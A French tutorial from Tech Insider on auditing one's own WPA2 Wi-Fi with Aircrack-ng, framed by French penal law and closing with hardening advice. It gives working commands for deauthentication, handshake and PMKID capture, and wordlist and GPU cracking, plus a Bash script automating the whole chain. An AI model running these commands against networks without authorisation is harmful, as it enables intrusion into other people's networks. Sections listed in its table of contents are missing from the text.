---
link: https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/
byline: Nadia Dubois
site: Tech Insider
date: 2026-09-25T21:27
excerpt: "Tutoriel Aircrack-ng 2026 : installer la suite, capturer un handshake
  WPA2, casser une clé et sécuriser son Wi-Fi en 13 étapes légales."
slurped: 2026-11-03T18:16
title: "Aircrack-ng : Auditer son Wi-Fi en 13 Étapes [2026]"
---

25 September 2026

23 min de lecture

Le 25 septembre 2026, la question revient chaque semaine dans les forums français de sécurité informatique : comment savoir si sa box Wi-Fi résiste vraiment à une attaque ? Freebox, Livebox, Bbox ou routeur d’entreprise, la majorité des foyers et petites structures françaises tournent encore en WPA2, un protocole que **Aircrack-ng** sait auditer depuis près de vingt ans. Ce tutoriel détaille, étape par étape, comment installer la suite, capturer un handshake, le casser avec une wordlist ou un GPU, puis corriger les failles trouvées. Chaque commande a été vérifiée sur Kali Linux et Debian, et chaque affirmation légale s’appuie sur le Code pénal français.

1. [Qu’est-ce qu’Aircrack-ng et pourquoi l’utiliser en 2026](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-0)
2. [Cadre légal : ce que dit le Code pénal avant de lancer une commande](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-1)
3. [Prérequis : matériel, système et versions nécessaires](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-2)
4. [Étape 1 : Installer la suite Aircrack-ng](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-3)
5. [Étape 2 : Identifier et brancher une carte Wi-Fi compatible](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-4)
6. [Étape 3 : Activer le mode moniteur avec airmon-ng](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-5)
7. [Étape 4 : Cartographier les réseaux à proximité avec airodump-ng](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-6)
8. [Étape 5 : Capturer le handshake WPA2 avec une désauthentification ciblée](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-7)
9. [Étape 6 : Vérifier le handshake avant de lancer le cassage](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-8)
10. [Étape 7 : Casser le mot de passe avec aircrack-ng et une wordlist](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-9)
11. [Construire sa propre wordlist avec crunch plutôt que rockyou.txt](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-10)
12. [Étape 8 : Accélérer le cassage avec Hashcat et un GPU](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-11)
13. [Étape 9 : L’attaque PMKID, une alternative sans handshake](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-12)
14. [Le cas particulier du WPA2-Enterprise (802.1X)](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-13)
15. [Étape 10 : Automatiser l’audit complet avec Wifite2](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-14)
16. [Étape 11 : Sécuriser son réseau après l’audit](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-15)
17. [Étape 12 : Rédiger un rapport d’audit exploitable](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-16)
18. [Étape 13 : Le script complet, un projet fonctionnel de bout en bout](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-17)
19. [Les erreurs courantes à éviter](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-18)
20. [Dépannage : résoudre les problèmes fréquents](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-19)
21. [Étendre l’audit : détecter un faux point d’accès avec airbase-ng](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-20)
22. [Astuces avancées pour aller plus loin](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-21)
23. [Foire aux questions](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-22)

1. [Aircrack-ng est-il légal en France ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-23)
2. [Aircrack-ng peut-il casser un réseau WPA3 ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-24)
3. [Quelle est la différence entre Aircrack-ng et Wifite2 ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-25)
4. [Faut-il obligatoirement un GPU pour casser un handshake WPA2 ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-26)
5. [Pourquoi ma carte Wi-Fi ne passe-t-elle pas en mode moniteur ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-27)
6. [Qu’est-ce que le PMKID et pourquoi simplifie-t-il l’audit ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-28)
7. [Comment savoir si mon propre réseau est vulnérable sans casser ma propre clé ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-29)
8. [Existe-t-il une alternative graphique à Aircrack-ng pour les débutants ?](https://tech-insider.org/fr/aircrack-ng-auditer-wifi-2026/#toc-30)

Avant d’aller plus loin, une clarification s’impose : ce guide s’adresse à des professionnels et particuliers qui testent **leur propre réseau** ou un réseau pour lequel ils détiennent une autorisation écrite. Aircrack-ng est un outil à double usage, comme Nmap ou Metasploit déjà couverts sur ce site. Utilisé sans consentement, il expose à des poursuites pénales détaillées plus bas.

Le Wi-Fi domestique reste une surface d’attaque souvent délaissée dans les audits de sécurité, qui se concentrent en priorité sur les applications web ou les serveurs exposés à Internet. Pourtant, un point d’accès mal configuré ouvre un accès direct au réseau local, aux imprimantes, aux caméras connectées et parfois aux postes de travail eux-mêmes, sans passer par le moindre pare-feu périmétrique. Pour une PME soumise à la directive NIS2, comme détaillé dans notre [guide de mise en conformité](https://tech-insider.org/fr/directive-nis2-conformite-etapes-2026/), l’audit Wi-Fi fait partie des vérifications de base que recommandent la plupart des cabinets d’audit avant toute certification.

Google · Sources préférées

Ne manquez aucune actu tech sur Google

Ajoutez Tech Insider une seule fois dans l'app Google pour retrouver nos articles dans vos suggestions.

[Ajouter](https://www.google.com/preferences/source?hl=fr&q=https%3A%2F%2Ftech-insider.org%2Ffr%2F)

## Qu’est-ce qu’Aircrack-ng et pourquoi l’utiliser en 2026

Aircrack-ng n’est pas un logiciel unique mais une suite de programmes en ligne de commande, chacun dédié à une phase de l’audit Wi-Fi. **Airmon-ng** bascule une carte réseau en mode moniteur, **airodump-ng** capture le trafic radio environnant, **aireplay-ng** injecte des paquets (notamment des trames de désauthentification), **aircrack-ng** lui-même casse les clés WEP et WPA/WPA2-PSK, et **airdecap-ng** déchiffre les captures une fois la clé obtenue. La dernière version taguée stable reste la 1.7, publiée le 10 mai 2022, mais le dépôt Git du projet a continué de recevoir des commits actifs jusqu’en septembre 2026, notamment autour de la détection des réseaux WPA3 et OWE dans airodump-ng. Cette activité se traduit concrètement dans les dépôts des distributions : Fedora a intégré le paquet 1.7-10 dans Fedora 43 en juillet 2025, puis l’a reconstruit deux fois pour Fedora 44 en janvier 2026, signe que le projet reste suivi de près malgré l’absence de nouvelle version taguée depuis 2022.

Ce point mérite d’être clair dès le départ : Aircrack-ng sait **détecter** un réseau WPA3-SAE, mais ne sait pas casser l’authentification SAE elle-même. Le périmètre réel de cracking de la suite reste le WEP (obsolète) et le WPA/WPA2-PSK, via capture de handshake à quatre voies ou via PMKID. Pour l’attaque WPA3, il faut se tourner vers des recherches académiques encore émergentes, largement hors de portée d’un audit standard. En pratique, la grande majorité des box grand public en France (Freebox, Livebox, Bbox) proposent encore un mode mixte WPA2/WPA3 ou du WPA2 pur par défaut, ce qui rend Aircrack-ng pleinement pertinent pour l’immense majorité des audits Wi-Fi domestiques et professionnels menés aujourd’hui.

La suite fonctionne main dans la main avec d’autres outils déjà couverts sur Tech Insider : [Wireshark](https://tech-insider.org/fr/wireshark-analyser-trafic-reseau-2026/) pour inspecter finement les trames capturées, [Nmap](https://tech-insider.org/fr/nmap-scanner-reseau-tutoriel-2026/) pour cartographier le réseau une fois l’accès obtenu, et [Hashcat](https://tech-insider.org/fr/hashcat-auditer-mots-de-passe-2026/) pour accélérer le cassage de mot de passe sur GPU. Ce tutoriel montre comment enchaîner ces briques dans un flux de travail unique.

## Cadre légal : ce que dit le Code pénal avant de lancer une commande

En France, l’accès ou le maintien frauduleux dans un système de traitement automatisé de données est encadré par l’**article 323-1 du Code pénal**. Le régime de sanctions distingue plusieurs niveaux de gravité, et il vaut mieux les connaître avant de brancher une carte Wi-Fi en mode moniteur sur un réseau qui n’est pas le sien.

|Situation|Peine d’emprisonnement|Amende|
|---|---|---|
|Accès ou maintien frauduleux simple (art. 323-1 al. 1)|3 ans|100 000 €|
|Suppression, altération de données ou atteinte au fonctionnement du système (art. 323-1 al. 2)|5 ans|150 000 €|
|Infraction visant un système de données à caractère personnel de l’État (art. 323-1 al. 3)|7 ans|300 000 €|

La bonne pratique professionnelle consiste à obtenir un mandat écrit avant toute intervention, à circonscrire précisément le périmètre testé (adresse, SSID, plage horaire) et à conserver une trace de cette autorisation. C’est exactement la même logique que pour un test d’intrusion classique documenté dans notre guide [Metasploit](https://tech-insider.org/fr/metasploit-framework-pentest-tutoriel-2026/) : sans preuve d’autorisation, l’outil le plus légitime devient une infraction. L’ANSSI (Agence nationale de la sécurité des systèmes d’information) publie régulièrement des recommandations sur ce sujet, consultables sur son [site officiel](https://www.ssi.gouv.fr/), et la veille juridique spécialisée [Legalis.net](https://www.legalis.net/) recense les jurisprudences récentes en matière d’accès frauduleux à un système informatique.

Cette exigence de mandat écrit rejoint une logique déjà familière aux lecteurs de notre [guide sur le bug bounty](https://tech-insider.org/fr/bug-bounty-debutant-premiere-faille-2026/) : un périmètre autorisé, défini par écrit, protège autant le prestataire que le client. Pour un audit Wi-Fi mené dans un cadre professionnel, ce document prend souvent la forme d’une simple lettre de mission signée par le responsable des lieux testés, mentionnant explicitement le SSID ou l’adresse MAC du point d’accès concerné, la date, et la nature des tests autorisés (capture passive, désauthentification, tentative de cassage).

## Prérequis : matériel, système et versions nécessaires

Avant de commencer, il faut réunir trois éléments : un système d’exploitation adapté, une carte Wi-Fi compatible avec le mode moniteur et l’injection de paquets, et la suite logicielle elle-même. Le tableau ci-dessous résume les versions à privilégier en septembre 2026, sachant que Debian a publié son paquet 1.7 sur cinq architectures dès septembre 2025 — 544 Ko pour l’image amd64, 529 Ko pour riscv64 — puis une build loong64 de 498 Ko en janvier 2026, preuve que le paquet reste activement maintenu sur l’ensemble des architectures supportées.

|Composant|Version recommandée|Remarque|
|---|---|---|
|Distribution|Kali Linux 2026.2 ou plus récent|Aircrack-ng préinstallé, voir notre [guide d’installation dans VirtualBox](https://tech-insider.org/fr/installer-kali-linux-virtualbox-lab-2026/)|
|Aircrack-ng|1.7 (dernière version stable) ou build Git à jour|Le dépôt reçoit des correctifs actifs, la version 1.7 date de mai 2022|
|Noyau Linux|Série 6.x avec pilotes mac80211|Le mode moniteur dépend du pilote, pas uniquement du noyau|
|Carte Wi-Fi|Chipset Atheros AR9271 (ex. Alfa AWUS036NHA) ou équivalent mac80211|Vérifier la compatibilité injection avant l’achat|
|Hashcat|Dernière version stable|Utile pour le cassage GPU en complément d’aircrack-ng|
|Python|3.11 ou supérieur|Nécessaire pour Wifite2 et hcxdumptool|

Le point le plus souvent négligé par les débutants est le choix de la carte Wi-Fi. Un adaptateur USB interne d’ordinateur portable fonctionne rarement en injection de paquets, car les fabricants bloquent ou limitent cette fonctionnalité au niveau du firmware. Le projet Aircrack-ng maintient une matrice de compatibilité distinguant les pilotes vendor, staging et mac80211 : seuls les pilotes mac80211 offrent une garantie raisonnable de mode moniteur fonctionnel, l’injection restant dépendante du chipset exact.

## Étape 1 : Installer la suite Aircrack-ng

Sur Kali Linux, Aircrack-ng est préinstallé, avec un paquet mis à jour régulièrement depuis le dépôt Git du projet : la version 1:1.7+git20230807.4bf83f1a-3 a ainsi été importée dans Kali en mai 2026. Sur une Debian ou Ubuntu classique, l’installation se fait en une commande.

```
sudo apt update
sudo apt install -y aircrack-ng

# Vérifier la version installée
aircrack-ng --version
```

Pour disposer de la version de développement la plus récente, avec les derniers correctifs de détection WPA3/OWE, il est possible de compiler depuis les sources, à l’image de Fedora Rawhide qui référençait en juillet 2026 le snapshot Git 1.7^20260331.gitf333a6a-15, lui-même reconstruit en juin 2026 pour assurer la compatibilité avec OpenSSL 4.0.

```
sudo apt install -y build-essential autoconf automake libtool \
  pkg-config libnl-3-dev libnl-genl-3-dev libssl-dev \
  ethtool shtool rfkill zlib1g-dev libpcap-dev libsqlite3-dev

git clone https://github.com/aircrack-ng/aircrack-ng.git
cd aircrack-ng
autoreconf -i
./configure --with-experimental
make
sudo make install
```

La sortie attendue de `aircrack-ng --version` confirme l’installation.

```
Aircrack-ng 1.7

  written by Thomas d'Otreppe de Bouvette and others
```

## Étape 2 : Identifier et brancher une carte Wi-Fi compatible

Une fois la carte USB branchée, il faut vérifier que le système la reconnaît et identifier le pilote utilisé.

```
lsusb
iw dev
airmon-ng
```

La commande `airmon-ng` sans argument liste les interfaces sans fil disponibles et leur pilote associé, ce qui permet de confirmer que le pilote chargé appartient bien à la famille mac80211 avant de poursuivre.

```
PHY     Interface       Driver          Chipset

phy0    wlan0           ath9k_htc       Qualcomm Atheros AR9271
```

## Étape 3 : Activer le mode moniteur avec airmon-ng

Le mode moniteur permet à la carte de capturer tout le trafic radio d’un canal donné, sans être associée à un point d’accès. Avant de l’activer, il faut arrêter les services qui pourraient entrer en conflit.

```
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```

La commande crée une nouvelle interface, généralement nommée `wlan0mon`. Une vérification avec `iwconfig` confirme le passage en mode Monitor.

```
wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.437 GHz  Tx-Power=20 dBm
```

## Étape 4 : Cartographier les réseaux à proximité avec airodump-ng

Airodump-ng balaie les canaux Wi-Fi et affiche en temps réel les points d’accès détectés ainsi que les clients connectés.

```
sudo airodump-ng wlan0mon
```

La sortie ressemble à ceci, avec le SSID cible, son adresse MAC (BSSID), le canal utilisé et le type de chiffrement.

```
 BSSID              PWR  Beacons   #Data  CH   MB   ENC  CIPHER  AUTH  ESSID

 AA:BB:CC:11:22:33   -42       58      12   6   130  WPA2 CCMP    PSK   MonReseauMaison
 DD:EE:FF:44:55:66   -61       33       2  11   270  WPA3 CCMP    SAE   Livebox-9F3A

 BSSID              STATION            PWR   Rate    Lost    Frames  Probe

 AA:BB:CC:11:22:33  11:22:33:44:55:66   -38    0 - 1     0        14
```

Le champ ENC indique clairement quels réseaux restent exploitables par la méthode décrite dans ce guide (WPA2) et lesquels basculent en WPA3-SAE, hors de portée du cassage classique. Une fois le BSSID cible identifié, il faut restreindre la capture à son canal exact pour ne pas perdre de paquets.

Chaque colonne de ce tableau porte une information exploitable pour prioriser les cibles d’un audit. Le tableau suivant détaille leur signification, utile pour un débutant qui découvre l’outil pour la première fois.

|Colonne|Signification|
|---|---|
|PWR|Puissance du signal reçu en dBm, plus la valeur se rapproche de 0 plus le point d’accès est proche|
|Beacons|Nombre de trames balises reçues, confirme que le point d’accès diffuse son SSID|
|#Data|Volume de paquets de données capturés, un chiffre qui grimpe vite indique un réseau actif avec des clients connectés|
|CH|Canal Wi-Fi utilisé, essentiel pour restreindre ensuite la capture avec l’option `-c`|
|ENC / CIPHER / AUTH|Protocole de chiffrement (WEP, WPA, WPA2, WPA3), algorithme (CCMP, TKIP) et méthode d’authentification (PSK, SAE, MGT pour l’Enterprise)|

```
sudo airodump-ng --bssid AA:BB:CC:11:22:33 -c 6 -w capture wlan0mon
```

## Étape 5 : Capturer le handshake WPA2 avec une désauthentification ciblée

Le handshake WPA2 à quatre voies s’échange au moment où un appareil se reconnecte au point d’accès. Plutôt qu’attendre indéfiniment, aireplay-ng envoie de brèves trames de désauthentification à un client déjà connecté, ce qui force une reconnexion quasi immédiate et donc la capture du handshake.

```
sudo aireplay-ng --deauth 5 -a AA:BB:CC:11:22:33 -c 11:22:33:44:55:66 wlan0mon
```

Dans le terminal airodump-ng resté ouvert en parallèle, l’apparition du texte `WPA handshake: AA:BB:CC:11:22:33` en haut de l’écran confirme la capture réussie.

## Étape 6 : Vérifier le handshake avant de lancer le cassage

Il arrive qu’un handshake apparaisse capturé mais soit en réalité incomplet ou corrompu, ce qui fait perdre un temps précieux au moment du cassage. Wireshark permet une vérification visuelle rapide, en filtrant sur `eapol` dans le fichier `.cap` généré.

```
wireshark capture-01.cap
# Dans la barre de filtre : eapol
```

Un handshake valide affiche quatre paquets EAPOL consécutifs entre le point d’accès et le client. Pour une vérification en ligne de commande, aircrack-ng lui-même signale l’absence de handshake exploitable dès le lancement de l’attaque.

## Étape 7 : Casser le mot de passe avec aircrack-ng et une wordlist

Une fois le handshake validé, aircrack-ng teste chaque mot d’une liste contre la clé capturée jusqu’à trouver une correspondance.

```
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b AA:BB:CC:11:22:33 capture-01.cap
```

En cas de succès, le terminal affiche la clé en clair.

```
                                 Aircrack-ng 1.7

      [00:02:14] 148021/150000 keys tested (1102.34 k/s)

      Time left: 2 seconds                          98.68%

                        KEY FOUND! [ soleil2024 ]

      Master Key     : 8A 3F ...
      Transient Key  : C1 09 ...
      EAPOL HMAC     : 7D 4E ...
```

Ce résultat illustre exactement le risque à corriger : une passphrase issue du dictionnaire, même complétée d’un chiffre, tombe rapidement face à une wordlist volumineuse. La vitesse réelle dépend entièrement de la longueur du mot de passe, de sa présence dans la liste utilisée et de la puissance CPU disponible, il n’existe pas de délai universel applicable à toutes les configurations.

## Construire sa propre wordlist avec crunch plutôt que rockyou.txt

La wordlist rockyou.txt, issue d’une fuite de données de 2009 touchant l’éditeur de jeux du même nom, reste la référence par défaut sur Kali Linux, avec environ 14 millions d’entrées. Elle couvre bien les mots de passe génériques mais rate systématiquement les passphrases construites autour d’un contexte précis : nom de la box, ville, date de naissance du foyer. Pour ces cas, l’outil **crunch** génère une liste sur mesure à partir de motifs connus.

```
sudo apt install -y crunch

# Génère toutes les combinaisons de 8 à 10 caractères
# commençant par "dupont" suivi de chiffres
crunch 8 10 0123456789 -t dupont@@@@ -o wordlist-dupont.txt
```

Une autre approche consiste à extraire du texte contextuel (site web de l’entreprise auditée, réseaux sociaux publics) avec **cewl**, puis à l’enrichir de règles de mutation avant de le soumettre à aircrack-ng ou Hashcat.

```
sudo apt install -y cewl
cewl https://exemple-entreprise-auditee.fr -w wordlist-contexte.txt --with-numbers
```

Cette étape change souvent l’issue d’un audit. Une wordlist générique échoue régulièrement là où une liste contextualisée retrouve la passphrase en quelques minutes, simplement parce qu’un utilisateur a choisi un mot de passe lié à son environnement immédiat plutôt qu’à une chaîne aléatoire.

## Étape 8 : Accélérer le cassage avec Hashcat et un GPU

Aircrack-ng travaille en CPU et devient lent face à une wordlist volumineuse ou à des règles de mutation complexes. Pour aller plus vite, il est courant de convertir la capture au format Hashcat et de basculer le calcul sur GPU, comme détaillé dans notre [guide dédié à Hashcat](https://tech-insider.org/fr/hashcat-auditer-mots-de-passe-2026/).

```
# Conversion du .cap vers le format hccapx via hcxpcapngtool
hcxpcapngtool -o capture.hc22000 capture-01.cap

# Cassage GPU avec Hashcat (mode 22000 = WPA-PBKDF2-PMKID+EAPOL)
hashcat -m 22000 capture.hc22000 /usr/share/wordlists/rockyou.txt
```

Le mode 22000 de Hashcat unifie le traitement des handshakes EAPOL classiques et des PMKID dans un seul format, ce qui simplifie le flux de travail par rapport aux anciens formats hccap et hccapx utilisés jusqu’en 2019.

## Étape 9 : L’attaque PMKID, une alternative sans handshake

Certains points d’accès exposent un identifiant PMKID (Pairwise Master Key Identifier) dans le tout premier message EAPOL, ce qui permet de tenter un cassage sans attendre ni provoquer de reconnexion client. Airodump-ng capture ce PMKID nativement dès qu’il apparaît dans le trafic, et l’outil **hcxdumptool**, plus spécialisé sur ce point précis, complète efficacement la suite Aircrack-ng pour cette technique.

```
sudo hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1
hcxpcapngtool -o pmkid.hc22000 capture.pcapng
```

Cette méthode reste limitée au périmètre WPA/WPA2 : un réseau basculé en WPA3-SAE pur n’expose pas de PMKID exploitable de la même façon, ce qui confirme pourquoi la migration vers WPA3 réduit concrètement la surface d’attaque disponible pour ce type d’audit.

## Le cas particulier du WPA2-Enterprise (802.1X)

Toutes les méthodes vues jusqu’ici visent le WPA2-Personal, identifié par le champ AUTH affichant PSK dans airodump-ng. De nombreux réseaux d’entreprise en France utilisent en réalité le WPA2-Enterprise, reconnaissable au champ AUTH affichant MGT, qui délègue l’authentification à un serveur RADIUS plutôt qu’à une passphrase unique partagée. Cracker un handshake WPA2-Enterprise avec la méthode classique de ce tutoriel ne fonctionne pas, puisqu’il n’existe pas de passphrase PSK unique à retrouver.

Sur ce type de réseau, l’angle d’attaque change de nature : il s’agit de déployer un faux point d’accès qui imite le serveur RADIUS légitime, via un outil comme **hostapd-wpe**, pour intercepter les identifiants d’un utilisateur qui se connecterait dessus par erreur. Cette technique dépasse le périmètre d’Aircrack-ng seul et sort du cadre de ce tutoriel, mais il est important de savoir reconnaître ce type de réseau avant de perdre du temps à tenter une capture de handshake PSK qui n’aboutira jamais.

## Étape 10 : Automatiser l’audit complet avec Wifite2

Wifite2 orchestre automatiquement le mode moniteur, le scan, la capture de handshake ou de PMKID, puis le cassage, en s’appuyant sur Aircrack-ng, Hashcat et hcxdumptool en arrière-plan. C’est un gain de temps réel pour un audit répété sur plusieurs réseaux, même si l’outil ne remplace pas la compréhension fine de chaque étape manuelle vue plus haut.

```
sudo apt install -y wifite
sudo wifite --kill
```

Le tableau suivant compare les quatre outils mobilisés dans ce tutoriel, pour choisir la bonne combinaison selon le contexte d’audit.

|Outil|Rôle principal|Moteur de calcul|Points forts|
|---|---|---|---|
|Aircrack-ng|Capture, injection, cassage WEP/WPA/WPA2|CPU|Suite complète, aucune dépendance externe|
|Wifite2|Orchestration automatisée|Appelle Aircrack-ng et Hashcat|Gain de temps sur des audits répétés|
|Hashcat|Cassage offline haute vitesse|GPU (et CPU)|Bien plus rapide sur wordlists volumineuses|
|hcxdumptool|Capture spécialisée PMKID/handshake|CPU (capture uniquement)|Capture sans attendre une reconnexion client|

## Étape 11 : Sécuriser son réseau après l’audit

Un audit n’a de valeur que s’il débouche sur des corrections. La première recommandation, sans surprise, concerne la passphrase elle-même : elle doit être longue, aléatoire, et absente de toute wordlist publique. La seconde concerne le protocole de chiffrement lui-même, WPA2 restant vulnérable aux techniques décrites dans ce guide alors que WPA3 ferme la porte au cassage hors ligne du handshake grâce à l’échange Simultaneous Authentication of Equals (SAE).

|Critère|WPA2-PSK|WPA3-SAE|
|---|---|---|
|Vulnérable au cassage offline du handshake|Oui, via wordlist ou GPU|Non, l’échange SAE empêche le cassage hors ligne classique|
|Vulnérable au PMKID|Oui, si le point d’accès l’expose|Non, mécanisme non applicable en SAE pur|
|Compatibilité matérielle|Quasi universelle|Dépend des appareils clients et du firmware du routeur|
|Adoption sur les box françaises|Encore dominante ou en mode mixte|Disponible en option sur les box récentes, activation manuelle fréquente|

D’autres réglages complètent la protection : désactiver le WPS si le routeur le propose encore activé par défaut, isoler les objets connectés sur un réseau invité distinct, et surveiller les tentatives de désauthentification anormales via des outils de détection réseau comme [Wireshark](https://tech-insider.org/fr/wireshark-analyser-trafic-reseau-2026/). Le Wi-Fi Alliance, organisme qui certifie les équipements Wi-Fi, détaille ces recommandations sur sa [page dédiée à la sécurité](https://www.wi-fi.org/discover-wi-fi/security).

## Étape 12 : Rédiger un rapport d’audit exploitable

Un audit Wi-Fi professionnel se conclut toujours par un rapport écrit, même succinct. Il doit contenir a minima : le périmètre exact testé (SSID, BSSID, date, heure), la méthode employée (handshake ou PMKID), le résultat obtenu sans divulguer la clé en clair dans un document partagé largement, et des recommandations priorisées. Ce document sert aussi de preuve de la nature autorisée de l’intervention, un point qui rejoint directement le cadre légal évoqué plus haut.

Dans un contexte professionnel, ce rapport gagne à distinguer trois niveaux de gravité, sur le modèle des audits de vulnérabilités classiques : critique (passphrase cassée en moins d’une heure avec une wordlist générique), moyen (passphrase résistante à rockyou.txt mais vulnérable à une liste contextualisée), et faible (aucune méthode testée n’a abouti dans le délai imparti). Cette gradation aide le destinataire non technique du rapport, souvent un dirigeant de PME plutôt qu’un ingénieur réseau, à prioriser ses actions correctives sans se perdre dans le détail des commandes exécutées.

## Étape 13 : Le script complet, un projet fonctionnel de bout en bout

Voici un script Bash qui enchaîne automatiquement les étapes manuelles vues plus haut, du passage en mode moniteur jusqu’à la tentative de cassage, pour un usage répété sur un réseau que vous êtes autorisé à auditer.

```
#!/bin/bash
# audit-wifi.sh - Audit Wi-Fi automatisé avec Aircrack-ng
# Usage : sudo ./audit-wifi.sh <interface> <bssid> <canal> <wordlist>

set -e

IFACE=$1
BSSID=$2
CHANNEL=$3
WORDLIST=$4
CAPDIR="/tmp/audit-wifi"

if [ -z "$WORDLIST" ]; then
  echo "Usage: $0    "
  exit 1
fi

mkdir -p "$CAPDIR"

echo "[1/5] Arrêt des services concurrents..."
airmon-ng check kill

echo "[2/5] Activation du mode moniteur sur $IFACE..."
airmon-ng start "$IFACE"
MON="${IFACE}mon"

echo "[3/5] Capture ciblée sur $BSSID (canal $CHANNEL)..."
timeout 45 airodump-ng --bssid "$BSSID" -c "$CHANNEL" -w "$CAPDIR/capture" "$MON" &
DUMP_PID=$!
sleep 5

echo "[4/5] Envoi de trames de désauthentification..."
aireplay-ng --deauth 5 -a "$BSSID" "$MON"
wait $DUMP_PID

echo "[5/5] Tentative de cassage avec $WORDLIST..."
aircrack-ng -w "$WORDLIST" -b "$BSSID" "$CAPDIR"/capture-01.cap

echo "Rapport disponible dans $CAPDIR"
airmon-ng stop "$MON"
service NetworkManager restart 2>/dev/null || true
```

Ce script se lance ainsi, avec les droits root nécessaires à la manipulation des interfaces réseau.

```
chmod +x audit-wifi.sh
sudo ./audit-wifi.sh wlan0 AA:BB:CC:11:22:33 6 /usr/share/wordlists/rockyou.txt
```

## Les erreurs courantes à éviter

- **Utiliser une carte Wi-Fi interne non compatible :** la majorité des puces intégrées aux ordinateurs portables bloquent l’injection de paquets au niveau du firmware. Le symptôme classique est un mode moniteur qui s’active sans erreur mais qui ne capture ensuite aucun paquet de données exploitable, ce qui fait perdre un temps précieux avant de comprendre que le matériel, et non la méthode, est en cause.
- **Oublier de tuer les processus concurrents :** NetworkManager ou wpa_supplicant peuvent reprendre la main sur l’interface et interrompre le mode moniteur en pleine capture, parfois en repassant discrètement l’interface en mode Managed sans message d’erreur explicite dans le terminal ouvert.
- **Se fier à une wordlist trop petite :** une liste de quelques milliers de mots ne couvre pas les passphrases un peu élaborées, ce qui donne une fausse impression de sécurité en cas d’échec du cassage. Un audit sérieux combine toujours une wordlist générique volumineuse et une liste contextualisée, comme décrit plus haut avec crunch et cewl.
- **Confondre détection WPA3 et cassage WPA3 :** voir un réseau étiqueté WPA3 dans airodump-ng ne signifie pas qu’il est vulnérable à la méthode décrite ici. Beaucoup de box récentes annoncent un mode mixte WPA2/WPA3, ce qui laisse malgré tout une porte d’entrée WPA2 exploitable tant que ce mode mixte reste actif.
- **Auditer un réseau sans autorisation écrite :** l’infraction reste caractérisée même si aucune donnée n’est modifiée, selon l’article 323-1 du Code pénal détaillé plus haut. La bonne pratique consiste à conserver une copie signée de l’autorisation avant même de brancher la carte réseau.
- **Négliger la vérification du handshake :** lancer un cassage sur une capture incomplète fait perdre un temps considérable pour un résultat nul, en particulier sur une wordlist volumineuse qui peut tourner plusieurs heures avant d’afficher un échec évitable.
- **Rester trop proche ou trop loin du point d’accès :** un signal trop faible dégrade la qualité de capture et peut faire passer à côté du handshake au moment critique, tandis qu’une distance trop réduite sature parfois le récepteur et introduit des paquets corrompus dans le fichier .cap.
- **Ignorer la mise à jour du firmware du routeur :** une passphrase forte ne compense pas une vulnérabilité logicielle non corrigée côté point d’accès, un rappel utile après avoir corrigé la clé Wi-Fi elle-même à l’issue de l’audit.

## Dépannage : résoudre les problèmes fréquents

- **« Monitor mode enabled » n’apparaît pas :** vérifiez le pilote avec `airmon-ng`. Certains chipsets nécessitent un pilote alternatif compilé manuellement plutôt que le pilote générique du noyau, en particulier les puces Realtek RTL88xx qui exigent souvent un module hors arborescence disponible sur le dépôt GitHub du fabricant.
- **Aucun handshake malgré plusieurs tentatives de désauthentification :** le client visé peut ignorer les trames non chiffrées grâce au Protected Management Frames (802.11w), de plus en plus fréquent sur les box récentes, ce qui rend la désauthentification classique inefficace. Dans ce cas, patienter pour une reconnexion naturelle (redémarrage du client, réveil d’un smartphone) reste souvent la seule option.
- **« fixed channel wlan0mon: -1 » dans airodump-ng :** réinitialisez le canal manuellement avec `iwconfig wlan0mon channel 6` avant de relancer la capture. Cette erreur survient fréquemment après un changement rapide entre deux cibles situées sur des canaux différents.
- **aircrack-ng renvoie « Passphrase not in dictionary » :** le mot de passe n’est simplement pas présent dans la wordlist testée. Il faut soit l’enrichir avec crunch ou cewl comme détaillé plus haut, soit basculer sur une attaque par masque ou par règles avec Hashcat, plus flexible qu’une simple liste statique.
- **La carte Wi-Fi se déconnecte pendant la capture :** un câble USB trop long ou une alimentation insuffisante sur un hub non alimenté cause souvent des coupures intermittentes. Un câble blindé de moins de deux mètres, branché directement sur un port de la machine, résout la majorité de ces cas.
